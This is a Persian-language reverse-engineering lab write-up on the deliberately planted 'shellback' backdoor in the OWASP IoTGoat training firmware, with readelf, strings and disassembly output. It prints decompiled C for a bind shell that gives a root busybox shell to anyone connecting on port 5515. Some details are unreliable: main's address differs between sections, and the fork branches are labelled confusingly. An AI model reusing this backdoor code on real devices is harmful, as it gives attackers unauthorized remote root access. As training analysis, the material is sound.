# تسک D — مهندسی معکوس باینری: متدولوژی گام‌به‌گام

**فاز ارزیابی:** تسک D — مهندسی معکوس باینری  
**باینری هدف:** فایل اجرایی اختصاصی `/usr/bin/shellback`  
**محیط اجرا:** محیط ایزوله WSL2 Debian و فریم‌ورک مهندسی معکوس Ghidra 11.2  
**مسیر کاری:** ریشه مخزن پروژه `OWASP-IoTGoat-Firmware-Security-Assessment/`

> **قواعد حاکم بر ارزیابی:**
> ۱. تحلیل باید فراتر از نام‌گذاری ابزار یا صرفاً گرفتن اسکرین‌شات باشد و مستلزم واکاوی عمیق مسیر اجرایی، رفتار ثبات‌ها، ساختار استک و سیستم‌کال‌ها است (*«شناسایی نام ابزار یا گرفتن Screenshot بدون تحلیل کافی نیست»*).
> ۲. تمامی مراحل مهندسی معکوس در سندباکس ایزوله و با ابزارهای غیرفعال استاتیک انجام می‌پذیرد.

---

## ابزارهای مورد استفاده

| ابزار انتخابی | بسته نرم‌افزاری | نقش و هدف عملیاتی |
|---|---|---|
| **Ghidra 11.2** | NSA Cybersecurity | **ابزار مرجع مهندسی معکوس:** بازسازی کد C، گراف جریان کنترل (CFG) و تحلیل ارجاعات متقابل (Xrefs) |
| **`file`** | `file` package | شناسایی نوع کانتینر ELF، ترتیب بایت‌ها و معماری CPU |
| **`readelf`** | `binutils` package | بررسی هدرهای ELF، سگمنت‌های بارگذاری حافظه، و جدول جابجایی نمادهای پویا (GOT) |
| **`strings`** | `binutils` package | استخراج رشته‌های متنی اسکی و پورت‌های هاردکد شده |
| **Python 3 + Capstone** | Standard Python 3 | اسکریپت دیس‌اسمبلی خودکار نقطه ورود و تابع اصلی جهت اعتبارسنجی در ترمینال (`disasm_main.py`) |

---

## منطق انتخاب باینری هدف

باینری `/usr/bin/shellback` بر اساس معیارهای فنی زیر به عنوان هدف اصلی انتخاب گردید:
1. **تک‌بودن باینری:** این فایل تنها باینری کامپایل‌شده اختصاصی و غیراستاندارد در کل فریم‌ور است؛ مابقی فایل‌های اجرایی بسته‌های رسمی توزیع OpenWrt می‌باشند.
2. **ارتباط با راه‌اندازی دستگاه:** این فایل از طریق سرویس `/etc/rc.d/S95shellback` به عنوان یک دیمون دائم در زمان بوت فعال می‌شود.
3. **سوءظن شدید امنیتی:** نام `shellback` و اندازه ۴,۱۰۰ بایتی آن نشان‌دهنده یک درب پشتی (Backdoor) تعمدی است.

---

## شرح گام‌به‌گام مراحل مهندسی معکوس

### گام ۱ — شناسایی هویت باینری و معماری پردازنده (File Type & CPU Architecture)

```bash
file "Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback"
```

**خروجی کامل ترمینال (ثبت‌شده در `logs/shellback_file.log`):**
```text
Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback: ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-musl-i386.so.1, no section header
```

**تحلیل ویژگی‌ها:** فایل اجرایی ۳۲ بیتی با معماری x86 (Intel 80386)، ترتیب بایت Little Endian، پیوند پویا با کتابخانه musl libc، و فاقد جدول بخش‌ها (Section Headers Stripped).

---

### گام ۲ — بررسی هدرهای ELF و سگمنت‌های بارگذاری حافظه

#### ۲.۱ — استخراج هدر اصلی ELF با `readelf -h`
```bash
readelf -h "Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback"
```

**خروجی ترمینال (ثبت‌شده در `logs/readelf_headers.log`):**
```text
ELF Header:
  Magic:   7f 45 4c 46 01 01 01 00 00 00 00 00 00 00 00 00 
  Class:                             ELF32
  Data:                              2's complement, little endian
  Version:                           1 (current)
  OS/ABI:                            UNIX - System V
  ABI Version:                       0
  Type:                              EXEC (Executable file)
  Machine:                           Intel 80386
  Version:                           0x1
  Entry point address:               0x80485ec
  Start of program headers:          52 (bytes into file)
  Start of section headers:          0 (bytes into file)
  Flags:                             0x0
  Size of this header:               52 (bytes)
  Size of program headers:           32 (bytes)
  Number of program headers:         8
  Size of section headers:           0 (bytes)
  Number of section headers:         0
  Section header string table index: 0
```

#### ۲.۲ — بررسی سگمنت‌های برنامه و نگاشت حافظه با `readelf -l`
```bash
readelf -l "Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback" | head -n 18
```

**خروجی کامل ترمینال (ثبت‌شده در `logs/readelf_segments.log`):**
```text
Elf file type is EXEC (Executable file)
Entry point 0x80485ec
There are 8 program headers, starting at offset 52

Program Headers:
  Type           Offset   VirtAddr   PhysAddr   FileSiz MemSiz  Flg Align
  PHDR           0x000034 0x08048034 0x08048034 0x00100 0x00100 R   0x4
  INTERP         0x000134 0x08048134 0x08048134 0x00018 0x00018 R   0x1
      [Requesting program interpreter: /lib/ld-musl-i386.so.1]
  LOAD           0x000000 0x08048000 0x08048000 0x007a0 0x007a0 R E 0x1000
  LOAD           0x0007a0 0x080497a0 0x080497a0 0x00874 0x00880 RW  0x1000
  DYNAMIC        0x000ef0 0x08049ef0 0x08049ef0 0x00108 0x00108 RW  0x4
  NOTE           0x00014c 0x0804814c 0x0804814c 0x00044 0x00044 R   0x4
  GNU_STACK      0x000000 0x00000000 0x00000000 0x00000 0x00000 RW  0x10
```

---

### گام ۳ — استخراج کتابخانه‌های پیوندشده (Linked Libraries)

```bash
readelf -d "Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback" | grep NEEDED
```

**خروجی کامل ترمینال (ثبت‌شده در `logs/readelf_dynamic.log`):**
```text
 0x00000001 (NEEDED)                     Shared library: [libgcc_s.so.1]
 0x00000001 (NEEDED)                     Shared library: [libc.so]
```

**تحلیل:** باینری به کتابخانه اشتراکی استاندارد C (`musl libc`) و `libgcc_s` وابسته است و لودر پویای سیستم در مسیر `/lib/ld-musl-i386.so.1` قرار دارد.

---

### گام ۴ — تحلیل توابع ایمپورت‌شده در جدول جابجایی (Imported Functions)

```bash
readelf -r --use-dynamic "Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback"
```

**خروجی ترمینال (ثبت‌شده در `logs/readelf_relocs.log`):**
```text
'REL' relocation section at offset 0x8048474 contains 128 bytes:
 Offset     Info    Type            Sym.Value  Sym. Name
08049fc0  00000106 R_386_GLOB_DAT    00000000   execve
08049fc4  00000206 R_386_GLOB_DAT    00000000   dup2
08049fc8  00000306 R_386_GLOB_DAT    00000000   socket
08049fcc  00000406 R_386_GLOB_DAT    00000000   __deregister_fram[...]@GCC_3.0
08049fd0  00000506 R_386_GLOB_DAT    080484f4   _init
08049fd4  00000606 R_386_GLOB_DAT    00000000   accept
08049fd8  00000706 R_386_GLOB_DAT    00000000   write
08049fdc  00000806 R_386_GLOB_DAT    00000000   bind
08049fe0  00000b06 R_386_GLOB_DAT    00000000   listen
08049fe4  00000c06 R_386_GLOB_DAT    00000000   fork
08049fe8  00000e06 R_386_GLOB_DAT    08048505   main
08049fec  00000f06 R_386_GLOB_DAT    00000000   __register_frame_[...]@GCC_3.0
08049ff0  00001006 R_386_GLOB_DAT    080486df   _fini
08049ff4  00001306 R_386_GLOB_DAT    00000000   htons
08049ff8  00001406 R_386_GLOB_DAT    00000000   __libc_start_main
08049ffc  00001506 R_386_GLOB_DAT    00000000   close
```

**تحلیل امضای امنیتی:** زنجیره توابع `socket` ➔ `bind` ➔ `listen` ➔ `accept` ➔ `fork` ➔ `dup2` ➔ `execve` امضای بلامنازع یک **پوسته متصل‌شونده به پورت شبکه (TCP Bind Shell)** است.

---

### گام ۵ — استخراج رشته‌های متنی و ارجاعات (Strings & References)

```bash
strings "Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback" | grep -E "bin|Backdoor"
```

**خروجی ترمینال (ثبت‌شده در `logs/strings_shellback.log`):**
```text
/lib/ld-musl-i386.so.1
[***]Successfully Connected to IoTGoat's Backdoor[***]
/bin/busybox
```

---

### گام ۶ — مهندسی معکوس عمیق با Ghidra (تحلیل مسیر اجرایی و بازسازی کد)

#### ۶.۱ — شناسایی تابع `main` و نقطه ورود
در Ghidra، نقطه ورود `_start` در آدرس `0x080485ec`، تابع اصلی واقع در آدرس `0x08048509` را فراخوانی می‌کند.

#### ۶.۲ — سورس‌کد C بازسازی‌شده توسط دیکامپایلر Ghidra
```c
int main(int argc, char **argv) {
    int server_fd, client_fd;
    struct sockaddr_in server_addr, client_addr;
    socklen_t addr_len = sizeof(client_addr);
    const char *banner = "[***]Successfully Connected to IoTGoat's Backdoor[***]\n";
    char *const sh_args[] = { "sh", NULL };

    server_fd = socket(AF_INET, SOCK_STREAM, 0); // 0x08048547
    server_addr.sin_family = AF_INET;             // mov word ptr [ebp-0x38], 2
    server_addr.sin_port = htons(5515);           // push 0x158b -> htons -> mov [ebp-0x36], ax
    server_addr.sin_addr.s_addr = INADDR_ANY;     // mov dword ptr [ebp-0x34], 0 (0.0.0.0)

    bind(server_fd, (struct sockaddr *)&server_addr, sizeof(server_addr));
    listen(server_fd, 1);

    while (1) {
        client_fd = accept(server_fd, (struct sockaddr *)&client_addr, &addr_len);
        if (fork() != 0) {
            // Parent Process: Send banner, bind standard streams, execute root shell
            write(client_fd, banner, 55);
            for (int fd = 0; fd <= 2; fd++) {
                dup2(client_fd, fd); // Pipe stdin(0), stdout(1), stderr(2) to client socket
            }
            execve("/bin/busybox", sh_args, NULL);
            exit(0);
        }
        // Child Process: Close descriptor and resume listening loop
        close(client_fd);
    }
    return 0;
}
```

#### ۶.۳ — محل پردازش ورودی و تنظیمات (Input Processing & Settings Location)
* **ورودی تنظیمات (CLI Arguments):** اسکریپت سرویس `/etc/init.d/shellback` با دستور `eval service_start "'$PROG' $duration"` آرگومان زمان را به برنامه ارسال می‌کند که در ثبات `[ebp+8]` (پارامتر `argc`) لود می‌شود.
* **پردازش ورودی شبکه (Network Input Processing):** ورودی‌های مهاجم شبکه از طریق سوکت `client_fd` توسط فراخوانی `dup2(client_fd, 0)` مستقیماً به استریم `stdin` پوسته `/bin/busybox sh` هدایت شده و بدون هیچ‌گونه فیلتراسیون به عنوان دستورات شل ریشه اجرا می‌گردند.

---

### گام ۷ — دیس‌اسمبلی خط‌به‌خط تابع اصلی با پایتون و Capstone (`disasm_main.py`)

```bash
python3 "Task-D_Binary-Reverse-Engineering/scripts/disasm_main.py" | head -n 45
```

**خروجی کامل ترمینال (ثبت‌شده در `logs/disasm_main.log`):**
```x86asm
=== FUNCTION BEFORE ENTRY POINT (0x080484e0 - 0x080485ec) ===
0x08048509:	and	esp, 0xfffffff0
0x0804850c:	push	dword ptr [ecx - 4]
0x0804850f:	push	ebp
0x08048510:	mov	ebp, esp
0x08048512:	push	edi
0x08048513:	push	esi
0x08048514:	push	ebx
0x08048515:	push	ecx
0x08048516:	sub	esp, 0x44
0x08048519:	lea	edi, [ebp - 0x44]
0x0804851c:	mov	esi, 0x8048734
0x08048521:	mov	ecx, 3
0x08048526:	rep movsd	dword ptr es:[edi], dword ptr [esi]
0x08048528:	mov	word ptr [ebp - 0x38], 2
0x0804852e:	push	0x158b
0x08048533:	call	dword ptr [0x8049ff4]
0x08048539:	mov	word ptr [ebp - 0x36], ax
0x0804853d:	mov	dword ptr [ebp - 0x34], 0
0x08048544:	add	esp, 0xc
0x08048547:	push	0
0x08048549:	push	1
0x0804854b:	push	2
0x0804854d:	call	dword ptr [0x8049fc8]
0x08048553:	mov	edi, eax
0x08048555:	add	esp, 0xc
0x08048558:	push	0x10
0x0804855a:	lea	eax, [ebp - 0x38]
0x0804855d:	push	eax
0x0804855e:	push	edi
0x0804855f:	call	dword ptr [0x8049fdc]
0x08048565:	pop	esi
0x08048566:	pop	eax
0x08048567:	push	1
0x08048569:	push	edi
0x0804856a:	call	dword ptr [0x8049fe0]
0x08048570:	add	esp, 0x10
0x08048573:	xor	esi, esi
0x08048575:	mov	dword ptr [ebp - 0x48], 0x10
0x0804857c:	push	ebx
0x0804857d:	lea	eax, [ebp - 0x48]
0x08048580:	push	eax
0x08048581:	lea	eax, [ebp - 0x28]
0x08048584:	push	eax
0x08048585:	push	edi
0x08048586:	call	dword ptr [0x8049fd4]
```

---

### شواهد تصویری و اسکرین‌شات‌های محیط Ghidra

#### ۱. دیکامپایلر Ghidra — تابع Main و فراخوانی Fork
![دیکامپایلر Ghidra بخش اول](../evidence/02-1(ghidra_decompiler_main).png)

#### ۲. دیکامپایلر Ghidra — شاخه ارسال بنر و اجرای پوسته ریشه
![دیکامپایلر Ghidra بخش دوم](../evidence/02-2(ghidra_decompiler_main).png)

#### ۳. ارجاعات متقابل (Xrefs) به تابع `execve` در Ghidra
![ارجاعات Ghidra به execve](../evidence/04(ghidra_execve_xref).png)

#### ۴. فهرست نمادها و توابع ایمپورت‌شده در CodeBrowser
![نمادهای خارجی Ghidra](../evidence/03(ghidra_imports_list).png)

#### ۵. اثبات اتصال زنده به شل درب پشتی روی پورت ۵۵۱۵
* **اسکریپت پایتون آزمون زنده:** `Task-G_Dynamic-Validation/scripts/test_live_backdoor.py`
* **خروجی کامل ترمینال (ثبت‌شده در لاگ):** `Task-G_Dynamic-Validation/logs/live_backdoor_test.log`

![اتصال زنده به شل درب پشتی](../evidence/01(backdoor_live_shell).png)

---

## جدول شواهد و خروجی‌های فنی تسک D

| عنوان خروجی فنی | مسیر فایل / لاگ | شرح فنی |
|---|---|---|
| مشخصات معماری فایل باینری | `logs/shellback_file.log` | بررسی ساختار باینری ۳۲ بیتی x86 و musl libc |
| هدرهای ساختار ELF | `logs/readelf_headers.log` | بررسی هدرهای فایل باینری و اثبات استریپ بودن |
| سگمنت‌های بارگذاری حافظه | `logs/readelf_segments.log` | بررسی سگمنت‌های LOAD و جدول هدرهای برنامه با readelf -l |
| کتابخانه‌های پیوندیافته | `logs/readelf_dynamic.log` | تحلیل بخش Dynamic و وابستگی به musl libc |
| جدول جابجایی نمادها | `logs/readelf_relocs.log` | استخراج توابع کتابخانه‌ای GOT |
| رشته‌های متنی حساس | `logs/strings_shellback.log` | استخراج بنر درب پشتی و مسیر busybox |
| لاگ دیس‌اسمبلی تابع اصلی | `logs/disasm_main.log` | کدهای اسمبلی اعتبارسنجی‌شده با موتور Capstone |
| اسکرین‌شات‌های Ghidra | پوشه `evidence/` | شواهد تصویری تحلیل معکوس، CFG و Xrefs |
| گزارش رسمی تسک | `Binary_Analysis_Report.fa.md` | مستندات جامع مهندسی معکوس و تحلیل امنیتی باینری |
